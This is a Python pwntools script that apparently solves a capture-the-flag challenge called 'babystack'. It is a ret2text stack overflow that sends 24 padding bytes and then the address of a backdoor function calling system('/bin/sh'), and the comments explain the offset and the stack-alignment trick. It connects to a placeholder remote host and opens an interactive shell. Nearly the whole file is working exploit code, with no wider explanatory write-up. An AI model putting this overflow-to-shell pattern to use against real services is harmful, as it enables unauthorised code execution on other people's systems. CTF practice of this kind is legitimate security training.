#!/usr/bin/env python3
# babystack — ret2text exploit
# x86-64, PIE off (0x400000), NX on, no canary, partial RELRO, not stripped.
#
# main() reads 0x20 (32) bytes into buf[16] at rbp-0x10 -> 16-byte overflow.
# Offset to saved RIP = 16 (buf) + 8 (saved rbp) = 24.
# backdoor@0x401186: system("/bin/sh").
#
# Enter at 0x401187 (skip `push rbp`) so rsp stays 16-byte aligned before
# `call system`; ret-ing to 0x401186 misaligns the stack and crashes glibc's
# movaps inside system().

from pwn import *

context(arch='amd64', os='linux', log_level='info')

host = 'HOST'   # remote host (fill in)
port = 9997     # remote port (fill in)

OFFSET = 24
BACKDOOR = 0x401187   # 0x401186 + 1 (skip push rbp for stack alignment)


def pwn():
    # CTF2/wetolink remote is TLS; local test uses process('./babystack')
    io = remote(host, port, ssl=True, sni=host)
    io.recvuntil(b'Input: ')
    payload = b'A' * OFFSET + p64(BACKDOOR)
    io.send(payload)          # exactly 32 bytes; the rest of stdin goes to the shell
    io.interactive()


if __name__ == '__main__':
    pwn()
